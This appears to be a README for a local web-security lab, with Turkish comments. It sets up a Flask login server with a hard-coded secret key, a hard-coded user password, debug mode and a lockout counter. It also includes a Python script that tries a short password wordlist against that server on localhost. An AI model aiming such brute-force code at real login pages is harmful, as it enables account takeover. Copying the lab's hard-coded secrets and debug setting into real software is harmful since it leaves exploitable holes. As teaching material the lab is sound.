# Web Security Brute Force Lab

## Description
A comprehensive educational lab demonstrating HTTP brute force attacks and session management vulnerabilities. This project is designed for learning web application security concepts in a controlled environment.

## Learning Objectives
- Understand HTTP brute force attack mechanisms
- Learn session management and cookie-based authentication
- Analyze server responses and headers for information disclosure
- Practice ethical security testing methodologies

## Technologies Used
- **Python 3.x** - Main programming language
- **Requests** - HTTP library for making requests
- **Flask** - Web framework for the target application
- **Session Management** - Cookie-based authentication

## !!! Note on Code Origin !!!
The Flask server code in this project was initially generated with AI assistance and then modified for educational purposes. The main learning value comes from understanding and experimenting with the security concepts demonstrated.

## The Server Code
# 1. Çalışma klasörü ve virtualenv oluştur / aktifleştir
mkdir -p ~/local_auth_lab
cd ~/local_auth_lab
python3 -m venv venv
source venv/bin/activate

# 2. Gerekli paketleri yükle
pip install --upgrade pip
pip install flask requests

# 3. app.py dosyasını oluştur (tam içerik aşağıdakiyle birebir aynı)
cat > app.py <<'PY'
from flask import Flask, request, render_template_string, session, redirect, url_for
from datetime import datetime, timedelta

app = Flask(__name__)
app.secret_key = "gizli-dev-key"  # sadece yerel test için

# Basit "veritabanı"
USERS = {"testuser": "s3cureP@ssw0rd"}

# Basit rate-limit / lockout mekanizması (uygulama yeniden başlatılınca sıfırlanır)
attempts = {}  # key -> {"count": int, "blocked_until": datetime or None}
LOCK_AFTER = 5
LOCK_TIME = timedelta(minutes=5)

LOGIN_FORM = """
<!doctype html>
<title>Local DVWA-lite</title>
<h2>Login</h2>
<form method="post" action="/login">
  <label>Username: <input name="username" /></label><br/>
  <label>Password: <input type="password" name="password" /></label><br/>
  <input type="submit" value="Login" />
</form>
<p>{{message}}</p>
"""

def client_key():
    # Yerel lab için basit; prod ortamda IP/başka bir anahtar kullan.
    return request.remote_addr or "local"

@app.route("/")
def index():
    if session.get("user"):
        return f"Hoşgeldin, {session['user']}! <a href='/logout'>Logout</a>"
    return redirect(url_for('login'))

@app.route("/login", methods=["GET", "POST"])
def login():
    key = client_key()
    now = datetime.utcnow()
    st = attempts.get(key, {"count": 0, "blocked_until": None})
    blocked_until = st.get("blocked_until")
    if blocked_until and now < blocked_until:
        remaining = int((blocked_until - now).total_seconds())
        return render_template_string(LOGIN_FORM, message=f"IP kilitli. Kalan saniye: {remaining}")

    msg = ""
    if request.method == "POST":
        user = request.form.get("username", "")
        pwd = request.form.get("password", "")
        if USERS.get(user) == pwd:
            # başarılı giriş
            attempts.pop(key, None)
            session["user"] = user
            return redirect(url_for("index"))
        else:
            # başarısız giriş: sayacı arttır
            st["count"] = st.get("count", 0) + 1
            if st["count"] >= LOCK_AFTER:
                st["blocked_until"] = now + LOCK_TIME
                msg = f"Çok fazla başarısız deneme. IP {LOCK_TIME} boyunca kilitlendi."
            else:
                msg = f"Giriş başarısız ({st['count']}/{LOCK_AFTER})."
            attempts[key] = st

    return render_template_string(LOGIN_FORM, message=msg)

@app.route("/logout")
def logout():
    session.pop("user", None)
    return redirect(url_for("login"))

if __name__ == "__main__":
    # Local test: sadece localhostta dinle
    app.run(host="127.0.0.1", port=5000, debug=True)
PY

# 4. attacker.py dosyasını oluştur (tam içerik aşağı)
cat > attacker.py <<'PY'
import requests
import time

URL = "http://127.0.0.1:5000/login"
wordlist = ["1234", "password", "letmein", "s3cureP@ssw0rd"]  # küçük, eğitim amaçlı liste

s = requests.Session()

for pw in wordlist:
    data = {"username": "testuser", "password": pw}
    try:
        r = s.post(URL, data=data, timeout=5)
    except Exception as e:
        print("İstek hatası:", e)
        break
    print(f"Tried {pw}: {r.status_code} — length {len(r.text)}")
    if "Hoşgeldin" in r.text or "Logout" in r.text:
        print("Başarılı giriş!", pw)
        break
    # etik eğitim: yavaş dene
    time.sleep(1.5)
PY

# 5. Dosyaların oluştuğunu doğrula
ls -la

# 6. Server'ı çalıştır (ayrı terminal açmak daha rahat)
# Eğer aynı terminalde kalmak istersen bu satırı çalıştır. Aksi halde yeni terminalde yap.
python3 app.py 

## Example Test 
![Example_Screenshot](Screenshot_2025-10-10_10_43_35.png)

## !!! Ethical Warning !!!
ONLY USE ON YOUR OWN LAB.
Unauthorized testing is illegal. You are responsible for your actions.

